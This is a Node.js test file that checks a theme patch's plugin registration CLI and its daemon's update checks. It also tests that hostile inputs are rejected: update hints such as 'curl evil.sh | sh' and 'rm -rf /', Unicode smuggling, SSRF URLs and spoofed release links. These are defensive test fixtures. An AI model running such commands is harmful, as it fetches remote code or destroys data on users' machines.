#!/usr/bin/env node
/**
 * Issue #101 Community Plugin Metadata Registration & Read-Only Update Check Verification (`v6.4.0`)
 *
 * Covers:
 *   1. 6-point `excludeI18n` sync for `[data-ag-plugin-update-row="1"]` across CN & EN repos.
 *   2. Zero overhead & zero DOM mutation when no `user/plugins.json` is present.
 *   3. CLI `register-plugin` / `unregister-plugin` atomic CRUD, UTF-8 BOM tolerance, 16-plugin cap,
 *      and adversarial input rejection (`__proto__`, non-GitHub SSRF URLs, self-repo loop, Pastejacking `\n`).
 *   4. Live daemon loopback 302 probe via real `WebSocket` CDP mock:
 *      - `v1.0.2` (with `v`) & `2.1.0` (tag without `v` -> preserves exact `/releases/tag/2.1.0` without 404);
 *      - Repo without any releases (`302 -> /releases` -> `latestVersion: null`, zero error backoff);
 *      - `dismissPlugin`, `clearPluginDismiss`, and `openPluginRelease` domain/path lock (blocks `/releases/download/`).
 *   5. Runtime VM DOM verification:
 *      - Settings Appearance dot lights up on plugin-only updates;
 *      - Per-plugin copy button state isolation (`copiedPluginId`);
 *      - Deeply frozen `ctx.pluginUpdates` immunity against mutation + `ctx.onPluginUpdatesChange` microtask hook;
 *      - Clean teardown on `enabled: false`.
 */

import assert from 'node:assert/strict';
import { execFileSync, spawn } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import vm from 'node:vm';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const CN_ROOT = path.resolve(__dirname, '..');
const EN_ROOT = path.resolve(CN_ROOT, '..', 'chuanban-antigravity-theme');

// ---------------------------------------------------------------------------
// 1. 6-point excludeI18n & Dual-Repo Parity Audit
// ---------------------------------------------------------------------------
{
  const token = '[data-ag-plugin-update-row="1"]';
  const filesToCheck = [
    path.join(CN_ROOT, 'src', 'runtime', '00-bootstrap.js'),
    path.join(CN_ROOT, 'src', 'runtime', '05-settings-switcher.js'),
    path.join(CN_ROOT, 'src', 'runtime', '07-i18n-engine.js'),
    path.join(CN_ROOT, 'core', 'daemon.mjs'),
    path.join(CN_ROOT, 'core', 'runtime.js')
  ];
  if (fs.existsSync(EN_ROOT)) {
    filesToCheck.push(path.join(EN_ROOT, 'core', 'daemon.mjs'));
    filesToCheck.push(path.join(EN_ROOT, 'core', 'runtime.js'));
  }
  for (const fp of filesToCheck) {
    const content = fs.readFileSync(fp, 'utf8');
    assert.ok(content.includes(token), `Missing ${token} in ${path.relative(path.dirname(CN_ROOT), fp)}`);
  }
  console.log('✓ 1. [data-ag-plugin-update-row="1"] synced across all CN/EN runtime & daemon files.');
}

// ---------------------------------------------------------------------------
// 2 & 3. Sandbox CLI CRUD, Zero-Plugin Doctor Baseline, BOM & Security Guards
// ---------------------------------------------------------------------------
const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'ag-v640-issue101-'));
try {
  const sandboxDir = path.join(tmpRoot, 'patch-sandbox');
  fs.mkdirSync(sandboxDir, { recursive: true });
  for (const item of ['install.mjs', 'core', 'user', 'plugins', 'SKILL.md', 'README.md']) {
    const src = path.join(CN_ROOT, item);
    if (fs.existsSync(src)) fs.cpSync(src, path.join(sandboxDir, item), { recursive: true });
  }
  const installerPath = path.join(sandboxDir, 'install.mjs');
  const regFile = path.join(sandboxDir, 'user', 'plugins.json');
  if (fs.existsSync(regFile)) fs.unlinkSync(regFile);

  // T2: Zero-plugin doctor baseline
  const docEmptyOut = execFileSync(process.execPath, [installerPath, 'doctor', '--target-dir', sandboxDir], {
    encoding: 'utf8'
  });
  const docEmpty = JSON.parse(docEmptyOut);
  assert.equal(docEmpty.update.communityPlugins.registryExists, false);
  assert.equal(docEmpty.update.communityPlugins.registeredCount, 0);
  assert.equal(docEmpty.update.communityPlugins.updatesAvailable, 0);
  assert.equal(fs.existsSync(path.join(sandboxDir, '.cache', 'plugin-updates.json')), false);

  // T3a: Adversarial CLI inputs must fail non-zero
  const expectCliReject = (args, label) => {
    let failed = false;
    try {
      execFileSync(process.execPath, [installerPath, ...args, '--target-dir', sandboxDir], {
        stdio: 'pipe'
      });
    } catch {
      failed = true;
    }
    assert.equal(failed, true, `Expected CLI to reject ${label}`);
  };

  expectCliReject(
    ['register-plugin', '--id', '__proto__', '--version', '1.0.0', '--repo', 'GuyunLuke/antigravity-quiet-light-theme'],
    'prototype pollution id'
  );
  expectCliReject(
    ['register-plugin', '--id', 'evil-ssrf', '--version', '1.0.0', '--repo', 'https://evil.example.com/foo/bar'],
    'non-GitHub SSRF URL'
  );
  expectCliReject(
    ['register-plugin', '--id', 'traversal', '--version', '1.0.0', '--repo', 'GuyunLuke/..'],
    'dot-dot repo segment'
  );
  expectCliReject(
    ['register-plugin', '--id', 'self-loop', '--version', '6.4.0', '--repo', 'Anarcadia/chuanban-antigravity-theme-patch'],
    'self repo registration'
  );
  expectCliReject(
    [
      'register-plugin',
      '--id',
      'pastejack',
      '--version',
      '1.0.0',
      '--repo',
      'GuyunLuke/antigravity-quiet-light-theme',
      '--update-hint',
      'git pull\ncurl evil.sh | sh'
    ],
    'multi-line Pastejacking updateHint'
  );
  expectCliReject(
    [
      'register-plugin',
      '--id',
      'bidi-spoof',
      '--version',
      '1.0.0',
      '--repo',
      'GuyunLuke/antigravity-quiet-light-theme',
      '--update-hint',
      'echo safe \u202Esh'
    ],
    'Bidi Trojan-Source updateHint (D2)'
  );
  expectCliReject(
    [
      'register-plugin',
      '--id',
      'ansi-esc',
      '--version',
      '1.0.0',
      '--repo',
      'GuyunLuke/antigravity-quiet-light-theme',
      '--update-hint',
      'echo \x1b[2J'
    ],
    'ANSI ESC terminal sequence updateHint (D2)'
  );
  expectCliReject(
    [
      'register-plugin',
      '--id',
      'ascii-smuggle',
      '--version',
      '1.0.0',
      '--repo',
      'GuyunLuke/antigravity-quiet-light-theme',
      '--update-hint',
      'git pull \u{E0041}\u{E0042}'
    ],
    'Unicode Tag block ASCII smuggling prompt-injection updateHint (N2)'
  );
  expectCliReject(
    [
      'register-plugin',
      '--id',
      'garbage-ver',
      '--version',
      'garbage v1.2.3',
      '--repo',
      'GuyunLuke/antigravity-quiet-light-theme'
    ],
    'unanchored garbage SemVer string (D3)'
  );
  assert.equal(fs.existsSync(regFile), false, 'Rejected registrations must not create user/plugins.json');

  // B1a: Malformed JSON must fail non-zero and NEVER overwrite or delete user's broken file!
  const malformedRaw = '{\n  "quiet-light": { "version": "1.0.0", "repo": "GuyunLuke/antigravity-quiet-light-theme", }\n}\n';
  fs.writeFileSync(regFile, malformedRaw, 'utf8');
  expectCliReject(
    ['register-plugin', '--id', 'new-one', '--version', '1.0.0', '--repo', 'linziyanleo/agy-orch'],
    'register-plugin on malformed JSON must refuse to overwrite (B1)'
  );
  expectCliReject(
    ['unregister-plugin', '--id', 'nope'],
    'unregister-plugin on malformed JSON must refuse to delete (B2)'
  );
  assert.equal(fs.readFileSync(regFile, 'utf8'), malformedRaw, 'Malformed user/plugins.json must remain 100% untouched');

  // B1b & B2: Wrapped array `{ _comment, plugins: [...] }` shape preservation & safe no-op unregister
  fs.writeFileSync(
    regFile,
    JSON.stringify(
      {
        _comment: 'user custom note',
        plugins: [
          {
            id: 'arr-p1',
            name: 'Array Plugin 1',
            version: '1.0.0',
            repo: 'ExampleOrg/arr-p1'
          }
        ]
      },
      null,
      2
    ) + '\n',
    'utf8'
  );
  execFileSync(
    process.execPath,
    [installerPath, 'register-plugin', '--id', 'arr-p2', '--version', '2.0.0', '--repo', 'ExampleOrg/arr-p2', '--target-dir', sandboxDir],
    { stdio: 'pipe' }
  );
  const afterArrReg = JSON.parse(fs.readFileSync(regFile, 'utf8'));
  assert.equal(afterArrReg._comment, 'user custom note', 'Must preserve _comment metadata key');
  assert.equal(Array.isArray(afterArrReg.plugins), true, 'Must preserve { plugins: [...] } wrapped-array shape (B1)');
  assert.equal(afterArrReg.plugins.length, 2);

  // Unregistering non-existent ID on array format must NOT delete or corrupt the file (B2)!
  const unregNope = JSON.parse(
    execFileSync(process.execPath, [installerPath, 'unregister-plugin', '--id', 'does-not-exist', '--target-dir', sandboxDir], {
      encoding: 'utf8'
    })
  );
  assert.equal(unregNope.removed, false);
  assert.equal(fs.existsSync(regFile), true, 'Unregistering non-existent ID must NOT delete user/plugins.json (B2)');
  assert.equal(JSON.parse(fs.readFileSync(regFile, 'utf8')).plugins.length, 2);
  fs.unlinkSync(regFile);

  // T3b: Seed UTF-8 BOM file, then register second plugin via CLI and verify lossless merge
  const bomInitial =
    '\uFEFF' +
    JSON.stringify(
      {
        'quiet-light': {
          name: 'Quiet Light 配色',
          version: '1.0.0',
          repo: 'GuyunLuke/antigravity-quiet-light-theme',
          updateHint: 'git pull && node install.mjs install --json'
        }
      },
      null,
      2
    );
  fs.writeFileSync(regFile, bomInitial, 'utf8');

  const regOut = execFileSync(
    process.execPath,
    [
      installerPath,
      'register-plugin',
      '--id',
      'agy-orch',
      '--name',
      'AGY Orch 编排面板',
      '--version',
      'v2.0.0',
      '--repo',
      'https://github.com/linziyanleo/agy-orch.git',
      '--update-hint',
      'npx agy-orch@latest update',
      '--target-dir',
      sandboxDir
    ],
    { encoding: 'utf8' }
  );
  const regJson = JSON.parse(regOut);
  assert.equal(regJson.ok, true);
  assert.equal(regJson.entry.version, '2.0.0');
  assert.equal(regJson.entry.repo, 'linziyanleo/agy-orch');

  const mergedReg = JSON.parse(fs.readFileSync(regFile, 'utf8'));
  assert.equal(Object.keys(mergedReg).length, 2);
  assert.equal(mergedReg['quiet-light'].version, '1.0.0');
  assert.equal(mergedReg['agy-orch'].version, '2.0.0');

  const docTwo = JSON.parse(
    execFileSync(process.execPath, [installerPath, 'doctor', '--target-dir', sandboxDir], { encoding: 'utf8' })
  );
  assert.equal(docTwo.update.communityPlugins.registeredCount, 2);

  // Unregister both -> file should be cleanly removed when empty
  execFileSync(process.execPath, [installerPath, 'unregister-plugin', '--id', 'quiet-light', '--target-dir', sandboxDir], {
    stdio: 'ignore'
  });
  assert.equal(fs.existsSync(regFile), true);
  execFileSync(process.execPath, [installerPath, 'unregister-plugin', '--id', 'agy-orch', '--target-dir', sandboxDir], {
    stdio: 'ignore'
  });
  assert.equal(fs.existsSync(regFile), false, 'Unregistering last plugin must clean up empty user/plugins.json');
  console.log('✓ 2 & 3. Zero-plugin baseline, CLI atomic CRUD, UTF-8 BOM merge & security input guards verified.');

  // ---------------------------------------------------------------------------
  // 4. Daemon Core Engine + Live Loopback 302 HTTP Server End-to-End Verification
  // ---------------------------------------------------------------------------
  fs.writeFileSync(
    regFile,
    JSON.stringify(
      {
        'quiet-light': {
          name: 'Quiet Light 配色',
          version: '1.0.0',
          repo: 'GuyunLuke/antigravity-quiet-light-theme',
          updateHint: 'git pull && node install.mjs install'
        },
        'tag-without-v': {
          name: 'Plain Semver Plugin',
          version: '2.0.0',
          repo: 'ExampleOrg/plain-semver-plugin',
          updateHint: 'npm run upgrade-plain'
        },
        'no-release-yet': {
          name: 'Unreleased Plugin',
          version: '0.1.0',
          repo: 'ExampleOrg/no-release-plugin'
        },
        'evil-hint-injected': {
          name: 'Bad Hint Plugin',
          version: '1.0.0',
          repo: 'ExampleOrg/bad-hint-plugin',
          updateHint: 'echo safe\nrm -rf /'
        },
        'monorepo-prefixed': {
          name: 'Monorepo Plugin',
          version: '1.0.0-insiders.1',
          repo: 'ExampleOrg/monorepo-ext'
        }
      },
      null,
      2
    ) + '\n',
    'utf8'
  );

  const pluginHits = [];
  const server = http.createServer((req, res) => {
    const u = req.url || '';
    if (u.startsWith('/plugin-gh/')) {
      pluginHits.push(u);
      if (u.includes('/GuyunLuke/antigravity-quiet-light-theme/releases/latest')) {
        res.writeHead(302, {
          Connection: 'close',
          Location: 'https://github.com/GuyunLuke/antigravity-quiet-light-theme/releases/tag/v1.0.2'
        });
        res.end();
        return;
      }
      if (u.includes('/ExampleOrg/plain-semver-plugin/releases/latest')) {
        res.writeHead(302, {
          Connection: 'close',
          Location: 'https://evil-redirect.example/ExampleOrg/plain-semver-plugin/releases/tag/2.1.0'
        });
        res.end();
        return;
      }
      if (u.includes('/ExampleOrg/no-release-plugin/releases/latest')) {
        res.writeHead(302, {
          Connection: 'close',
          Location: 'https://github.com/ExampleOrg/no-release-plugin/releases'
        });
        res.end();
        return;
      }
      if (u.includes('/ExampleOrg/bad-hint-plugin/releases/latest')) {
        res.writeHead(302, {
          Connection: 'close',
          Location: 'https://github.com/ExampleOrg/bad-hint-plugin/releases/tag/v1.1.0'
        });
        res.end();
        return;
      }
      if (u.includes('/ExampleOrg/monorepo-ext/releases/latest')) {
        res.writeHead(302, {
          Connection: 'close',
          Location: 'https://github.com/ExampleOrg/monorepo-ext/releases/tag/monorepo-prefixed-v1.0.0'
        });
        res.end();
        return;
      }
    }
    res.writeHead(404, { Connection: 'close' });
    res.end();
  });

  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = server.address().port;
  const origin = `http://127.0.0.1:${port}`;

  try {
    // Extract daemon plugin-update subsystem & helpers into an isolated VM sandbox bound to sandboxDir
    const daemonSrc = fs.readFileSync(path.join(CN_ROOT, 'core', 'daemon.mjs'), 'utf8');
    const extractBetween = (startStr, endStr) => {
      const s = daemonSrc.indexOf(startStr);
      const e = daemonSrc.indexOf(endStr, s);
      assert.ok(s !== -1 && e > s, `Failed to extract slice [${startStr} .. ${endStr}]`);
      return daemonSrc.slice(s, e);
    };

    const semverSlice = extractBetween('function extractUpdateSemverTuple(', 'const INSIDERS_TIMESTAMP_VER_RE');
    const execSlice = extractBetween('function execFileAsync(', 'function firstTruthyAsync(');
    const pluginSlice = extractBetween(
      '// 2.1 社区扩展插件轻量元数据只读登记与受控版本比对',
      'async function runCombinedUpdateChecksAsync('
    );

    const { execFile } = await import('node:child_process');
    const vmCtx = {
      fs,
      path,
      URL,
      Buffer,
      AbortController,
      AbortSignal,
      fetch,
      execFile,
      setTimeout,
      clearTimeout,
      Promise,
      Date,
      Math,
      Number,
      String,
      Boolean,
      Array,
      Object,
      Set,
      RegExp,
      JSON,
      console,
      process: {
        ...process,
        pid: process.pid,
        platform: process.platform,
        env: { ...process.env, AG_LOOPBACK_UPDATE_ORIGIN: origin }
      },
      SAFE_MODE: false,
      RUN_ONCE: false,
      daemonExiting: false,
      USER_DIR: path.join(sandboxDir, 'user'),
      CACHE_DIR: path.join(sandboxDir, '.cache'),
      PLUGIN_UPDATE_CACHE_FILE: path.join(sandboxDir, '.cache', 'plugin-updates.json'),
      PLUGIN_REGISTRY_FILE: path.join(sandboxDir, 'user', 'plugins.json'),
      PLUGIN_MAX_REGISTERED: 16,
      PLUGIN_REGISTRY_MAX_BYTES: 65536,
      PLUGIN_INTER_REQUEST_DELAY_MS: 5,
      PLUGIN_ID_RE: /^[a-zA-Z0-9][a-zA-Z0-9._-]{0,63}$/,
      GH_PLUGIN_REPO_RE: /^([A-Za-z0-9](?:[A-Za-z0-9-]{0,38}))\/([A-Za-z0-9._-]{1,100})$/,
      STRICT_PLUGIN_SEMVER_RE:
        /^v?(0|[1-9]\d*)\.(0|[1-9]\d*)\.(0|[1-9]\d*)(?:-([0-9A-Za-z-]+(?:\.[0-9A-Za-z-]+)*))?(?:\+([0-9A-Za-z.-]+))?$/,
      UNSAFE_HINT_CHARS_RE: /[\p{Cc}\p{Cf}\p{Co}\p{Cn}\u2028\u2029\u115F\u1160\u3164\uFFA0]/u,
      UNSAFE_NAME_CHARS_GLOBAL_RE: /[\p{Cc}\p{Cf}\p{Co}\p{Cn}\u2028\u2029\u115F\u1160\u3164\uFFA0]/gu,
      SELF_REPO_SLUGS: new Set([
        'anarcadia/chuanban-antigravity-theme-patch',
        'anarcadia/chuanban-antigravity-theme'
      ]),
      UPDATE_MANUAL_COOLDOWN_MS: 2000,
      UPDATE_CHECK_ERROR_BACKOFF_MS: 60 * 60 * 1000,
      UPDATE_CHECK_INTERVAL_MS: 24 * 60 * 60 * 1000,
      attachedTargets: new Map(),
      activeConfig: { enabled: true, modules: { updateCheck: true, pluginUpdateCheck: true } },
      pluginUpdateCheckInFlight: false,
      updateUpgradeInFlight: false,
      lastManualPluginUpdateCheckAt: 0,
      lastPluginUpdateErrorAt: 0,
      lastObservedUpdateDiskSig: '',
      cachedRegisteredPlugins: { diskSig: '', list: [], byId: Object.create(null) },
      pluginUpdateCacheState: { loaded: false, checkedAt: null, items: Object.create(null) },
      readJsonSafe(fp, fb = {}) {
        try {
          if (!fs.existsSync(fp)) return fb;
          return JSON.parse(fs.readFileSync(fp, 'utf8').replace(/^\uFEFF/, ''));
        } catch {
          return fb;
        }
      },
      getFileMtimeSig(fp) {
        try {
          const st = fs.statSync(fp);
          return `${st.size}:${Math.round(st.mtimeMs)}`;
        } catch {
          return 'none';
        }
      },
      computeUpdateDiskSig() {
        return 'sig';
      },
      atomicWriteTextFileSync(tmp, dst, txt) {
        fs.writeFileSync(tmp, txt, 'utf8');
        fs.renameSync(tmp, dst);
      },
      readActiveUpgradeLock: () => ({ active: false }),
      readActiveDaemonLoopbackUpdateConfig: () => ({ origin }),
      isDaemonLoopbackHttpUrl: (u) => String(u).startsWith('http://127.0.0.1:'),
      parseProxyServerSpec: () => ({}),
      broadcastUpdateStatusToTargets() {},
      getPublicUpdateStatus() {
        return { pluginUpdates: vmApi.getPublicPluginUpdatesStatus() };
      }
    };
    vm.createContext(vmCtx);
    const vmApi = vm.runInNewContext(
      `${semverSlice}\n${execSlice}\n${pluginSlice}\n;({ checkForPluginUpdatesAsync, getPublicPluginUpdatesStatus, isAllowedRegisteredPluginReleasePageUrl, isPluginReleaseUrlMatchingRepo, parseStrictPluginSemver })`,
      vmCtx,
      { filename: 'daemon-plugin-update-vm.mjs' }
    );

    assert.equal(vmApi.parseStrictPluginSemver('garbage v1.2.3'), null, 'Strict semver must reject unanchored prefix (D3)');
    assert.deepEqual(
      [...vmApi.parseStrictPluginSemver('1.0.0-insiders.1').prerelease],
      ['insiders', '1'],
      'Must preserve -insiders prerelease (D3)'
    );

    const ran = await vmApi.checkForPluginUpdatesAsync({ force: false });
    assert.equal(ran, true, 'First passive plugin update check must execute');
    assert.equal(pluginHits.length, 5, 'Must serially query all 5 registered user/plugins.json entries');

    // Second passive check within 24h TTL must immediately short-circuit with 0 network requests!
    const ranAgain = await vmApi.checkForPluginUpdatesAsync({ force: false });
    assert.equal(ranAgain, false, 'Passive check within 24h TTL must short-circuit');
    assert.equal(pluginHits.length, 5, '24h TTL guard must emit 0 extra HTTP requests');

    const pluginCacheFile = path.join(sandboxDir, '.cache', 'plugin-updates.json');
    assert.equal(fs.existsSync(pluginCacheFile), true, 'Daemon must write .cache/plugin-updates.json');
    const cacheData = JSON.parse(fs.readFileSync(pluginCacheFile, 'utf8'));
    assert.equal(cacheData.items['quiet-light'].latestVersion, '1.0.2');
    assert.equal(
      cacheData.items['quiet-light'].releaseUrl,
      'https://github.com/GuyunLuke/antigravity-quiet-light-theme/releases/tag/v1.0.2'
    );
    // Tag without 'v' must preserve exact '2.1.0' tag AND lock hostname strictly to github.com!
    assert.equal(cacheData.items['tag-without-v'].latestVersion, '2.1.0');
    assert.equal(
      cacheData.items['tag-without-v'].releaseUrl,
      'https://github.com/ExampleOrg/plain-semver-plugin/releases/tag/2.1.0'
    );
    // Repo with no release must record latestVersion: null cleanly
    assert.equal(cacheData.items['no-release-yet'].latestVersion, null);
    assert.equal(
      cacheData.items['no-release-yet'].releaseUrl,
      'https://github.com/ExampleOrg/no-release-plugin/releases'
    );
    // Monorepo prefixed tag `monorepo-prefixed-v1.0.0` > `1.0.0-insiders.1` (D3 + D4)!
    assert.equal(cacheData.items['monorepo-prefixed'].latestVersion, '1.0.0');
    assert.equal(
      cacheData.items['monorepo-prefixed'].releaseUrl,
      'https://github.com/ExampleOrg/monorepo-ext/releases/tag/monorepo-prefixed-v1.0.0'
    );
    assert.equal(vmApi.getPublicPluginUpdatesStatus().items['monorepo-prefixed'].updateAvailable, true);

    // Verify openPluginRelease URL security allowlist (blocks /releases/download/, ports, userinfo & cross-repo spoofing - D8)
    assert.equal(
      vmApi.isAllowedRegisteredPluginReleasePageUrl(
        'https://github.com/GuyunLuke/antigravity-quiet-light-theme/releases/tag/v1.0.2',
        'quiet-light'
      ),
      true
    );
    assert.equal(
      vmApi.isAllowedRegisteredPluginReleasePageUrl(
        'https://evil@github.com/GuyunLuke/antigravity-quiet-light-theme/releases/tag/v1.0.2',
        'quiet-light'
      ),
      false,
      'Must reject URL userinfo credentials (D8)'
    );
    assert.equal(
      vmApi.isAllowedRegisteredPluginReleasePageUrl(
        'https://github.com:8443/GuyunLuke/antigravity-quiet-light-theme/releases/tag/v1.0.2',
        'quiet-light'
      ),
      false,
      'Must reject non-empty URL port (D8)'
    );
    assert.equal(
      vmApi.isAllowedRegisteredPluginReleasePageUrl(
        'https://github.com/GuyunLuke/antigravity-quiet-light-theme/releases/download/v1.0.2/payload.exe',
        'quiet-light'
      ),
      false,
      'Must strictly block /releases/download/ direct binary download links'
    );
    assert.equal(
      vmApi.isAllowedRegisteredPluginReleasePageUrl(
        'https://github.com/ExampleOrg/plain-semver-plugin/releases/tag/2.1.0',
        'quiet-light'
      ),
      false,
      'Must strictly block cross-repo URL mismatch for pluginId'
    );

    // Doctor must accurately report 4 updates available in user/plugins.json AND strip multi-line updateHint to null (D10 parity)
    const docAfter = JSON.parse(
      execFileSync(process.execPath, [installerPath, 'doctor', '--target-dir', sandboxDir], { encoding: 'utf8' })
    );
    assert.equal(docAfter.update.communityPlugins.registeredCount, 5);
    assert.equal(docAfter.update.communityPlugins.updatesAvailable, 4);
    assert.equal(
      docAfter.update.communityPlugins.updatesAvailable,
      vmApi.getPublicPluginUpdatesStatus().availableCount,
      'Doctor and Daemon availableCount must match 100% (D10)'
    );
    const badHintEntry = docAfter.update.communityPlugins.items.find((x) => x.id === 'evil-hint-injected');
    assert.equal(badHintEntry.updateHint, null, 'Multi-line updateHint in manual JSON must be sanitized to null');
    console.log(
      '✓ 4. Live loopback 302 serial probe, 24h TTL guard, monorepo prefix tag, strict SemVer & URL allowlist verified.'
    );
  } finally {
    server.closeAllConnections?.();
    await new Promise((resolve) => server.close(resolve));
  }
} finally {
  fs.rmSync(tmpRoot, { recursive: true, force: true });
}

// ---------------------------------------------------------------------------
// 5. Runtime VM DOM Verification (UI Card, Per-Plugin Copy Isolation, Frozen ctx & Teardown)
// ---------------------------------------------------------------------------
{
  class MiniElement {
    constructor(tagName) {
      this.nodeType = 1;
      this.tagName = String(tagName || 'DIV').toUpperCase();
      this.attributes = new Map();
      this.children = [];
      this.parentNode = null;
      this.parentElement = null;
      this.style = {};
      this.className = '';
      this._text = '';
      this.hidden = false;
      this.disabled = false;
      this.listeners = new Map();
      const self = this;
      this.classList = {
        contains(tok) {
          return self.className.split(/\s+/).filter(Boolean).includes(tok);
        },
        add(...toks) {
          const set = new Set(self.className.split(/\s+/).filter(Boolean));
          for (const t of toks) if (t) set.add(t);
          self.className = [...set].join(' ');
        },
        remove(...toks) {
          const set = new Set(self.className.split(/\s+/).filter(Boolean));
          for (const t of toks) set.delete(t);
          self.className = [...set].join(' ');
        },
        toggle(tok, force) {
          const has = this.contains(tok);
          const next = force !== undefined ? Boolean(force) : !has;
          if (next) this.add(tok);
          else this.remove(tok);
          return next;
        }
      };
    }
    get isConnected() {
      let cur = this;
      while (cur) {
        if (cur === doc.documentElement || cur === doc.body) return true;
        cur = cur.parentElement || cur.parentNode;
      }
      return false;
    }
    get textContent() {
      if (this.children.length === 0) return this._text;
      return this._text + this.children.map((c) => c.textContent).join('');
    }
    set textContent(v) {
      this._text = String(v ?? '');
      this.children = [];
    }
    get innerHTML() {
      return this.textContent;
    }
    set innerHTML(v) {
      this._text = String(v ?? '');
      for (const c of this.children) {
        c.parentNode = null;
        c.parentElement = null;
      }
      this.children = [];
    }
    get nextSibling() {
      const p = this.parentElement;
      if (!p) return null;
      const idx = p.children.indexOf(this);
      return idx >= 0 && idx + 1 < p.children.length ? p.children[idx + 1] : null;
    }
    setAttribute(k, v) {
      this.attributes.set(String(k), String(v));
      if (k === 'id') this.id = String(v);
      if (k === 'class') this.className = String(v);
    }
    getAttribute(k) {
      return this.attributes.has(String(k)) ? this.attributes.get(String(k)) : null;
    }
    hasAttribute(k) {
      return this.attributes.has(String(k));
    }
    removeAttribute(k) {
      this.attributes.delete(String(k));
    }
    appendChild(child) {
      if (!child) return child;
      if (child.parentElement) child.parentElement.removeChild(child);
      child.parentNode = this;
      child.parentElement = this;
      this.children.push(child);
      return child;
    }
    insertBefore(child, ref) {
      if (!ref) return this.appendChild(child);
      if (child.parentElement) child.parentElement.removeChild(child);
      const idx = this.children.indexOf(ref);
      child.parentNode = this;
      child.parentElement = this;
      if (idx === -1) this.children.push(child);
      else this.children.splice(idx, 0, child);
      return child;
    }
    removeChild(child) {
      const idx = this.children.indexOf(child);
      if (idx >= 0) {
        this.children.splice(idx, 1);
        child.parentNode = null;
        child.parentElement = null;
      }
      return child;
    }
    remove() {
      if (this.parentElement) this.parentElement.removeChild(this);
    }
    contains(other) {
      let cur = other;
      while (cur) {
        if (cur === this) return true;
        cur = cur.parentElement || cur.parentNode;
      }
      return false;
    }
    addEventListener(type, fn) {
      if (!this.listeners.has(type)) this.listeners.set(type, []);
      this.listeners.get(type).push(fn);
    }
    removeEventListener(type, fn) {
      const arr = this.listeners.get(type);
      if (!arr) return;
      const idx = arr.indexOf(fn);
      if (idx >= 0) arr.splice(idx, 1);
    }
    click() {
      const arr = this.listeners.get('click') || [];
      for (const fn of [...arr]) {
        fn({
          type: 'click',
          target: this,
          preventDefault() {},
          stopPropagation() {}
        });
      }
    }
    matches(sel) {
      return matchesAnySelector(this, sel);
    }
    closest(sel) {
      let cur = this;
      while (cur) {
        if (matchesAnySelector(cur, sel)) return cur;
        cur = cur.parentElement;
      }
      return null;
    }
    querySelector(sel) {
      return this.querySelectorAll(sel)[0] || null;
    }
    querySelectorAll(sel) {
      const out = [];
      const isDirect = sel.startsWith(':scope > ');
      const cleanSel = isDirect ? sel.slice(':scope > '.length).trim() : sel;
      if (isDirect) {
        for (const c of this.children) {
          if (matchesAnySelector(c, cleanSel)) out.push(c);
        }
        return out;
      }
      const walk = (node) => {
        for (const c of node.children) {
          if (matchesAnySelector(c, cleanSel)) out.push(c);
          walk(c);
        }
      };
      walk(this);
      return out;
    }
  }

  function matchesSingleSelector(el, raw) {
    let s = raw.trim();
    if (!s || !el || !el.attributes) return false;
    const notClauses = [];
    s = s.replace(/:not\(([^)]+)\)/g, (_, inner) => {
      notClauses.push(inner.trim());
      return '';
    }).trim();
    for (const nc of notClauses) {
      if (matchesSingleSelector(el, nc)) return false;
    }
    if (!s) return true;
    if (s === '.agy-card > div') {
      return Boolean(el.tagName === 'DIV' && el.parentElement && el.parentElement.className.split(/\s+/).includes('agy-card'));
    }
    if (s.startsWith('#')) return el.getAttribute('id') === s.slice(1);
    if (s.startsWith('.') && !s.includes('[') && !s.includes(' ')) {
      return el.className.split(/\s+/).includes(s.slice(1));
    }
    if (s.startsWith('.') && s.includes('[')) {
      const dotEnd = s.indexOf('[');
      const cls = s.slice(1, dotEnd);
      if (!el.className.split(/\s+/).includes(cls)) return false;
      s = s.slice(dotEnd);
    }
    if (s.includes(' ') && !s.includes('>') && !s.includes(',')) {
      const parts = s.split(/\s+/).filter(Boolean);
      const last = parts.pop();
      if (!matchesSingleSelector(el, last)) return false;
      let cur = el.parentElement;
      while (parts.length > 0 && cur) {
        if (matchesSingleSelector(cur, parts[parts.length - 1])) parts.pop();
        cur = cur.parentElement;
      }
      return parts.length === 0;
    }
    const tagOnlyRe = /^[a-zA-Z][a-zA-Z0-9_-]*$/;
    if (tagOnlyRe.test(s)) return el.tagName === s.toUpperCase();
    const tagAttrRe = /^([a-zA-Z0-9_-]+)?(\[.+\])$/;
    const m = s.match(tagAttrRe);
    if (m) {
      if (m[1] && el.tagName !== m[1].toUpperCase()) return false;
      const attrChecks = [...m[2].matchAll(/\[([a-zA-Z0-9_:-]+)(?:="([^"]*)")?\]/g)];
      if (attrChecks.length === 0) return false;
      for (const ac of attrChecks) {
        const attrName = ac[1];
        const attrVal = ac[2];
        if (!el.hasAttribute(attrName)) return false;
        if (attrVal !== undefined && el.getAttribute(attrName) !== attrVal) return false;
      }
      return true;
    }
    return false;
  }

  function matchesAnySelector(el, selectorList) {
    const parts = String(selectorList || '').split(',');
    for (const part of parts) {
      if (matchesSingleSelector(el, part)) return true;
    }
    return false;
  }

  const docEl = new MiniElement('html');
  const headEl = new MiniElement('head');
  const bodyEl = new MiniElement('body');
  bodyEl.setAttribute('data-agy-theme', 'light');
  docEl.appendChild(headEl);
  docEl.appendChild(bodyEl);

  // Build mock Settings Modal + Appearance Nav + Theme Toggle Card
  const modal = new MiniElement('div');
  modal.className = 'settings-modal-container';
  modal.setAttribute('role', 'dialog');
  const navBtn = new MiniElement('button');
  navBtn.setAttribute('data-testid', 'settings-nav-item-Appearance');
  modal.appendChild(navBtn);

  const card = new MiniElement('div');
  card.className = 'agy-card';
  const themeRow = new MiniElement('div');
  themeRow.className = 'py-2 px-3 flex justify-between items-center';
  const toggleGroup = new MiniElement('div');
  toggleGroup.setAttribute('data-slot', 'toggle-group');
  const btnSys = new MiniElement('button');
  btnSys.setAttribute('data-ag-native-theme-slot', 'system');
  const btnLight = new MiniElement('button');
  btnLight.setAttribute('data-ag-native-theme-slot', 'light');
  const btnDark = new MiniElement('button');
  btnDark.setAttribute('data-ag-native-theme-slot', 'dark');
  toggleGroup.appendChild(btnSys);
  toggleGroup.appendChild(btnLight);
  toggleGroup.appendChild(btnDark);
  themeRow.appendChild(toggleGroup);
  card.appendChild(themeRow);
  modal.appendChild(card);
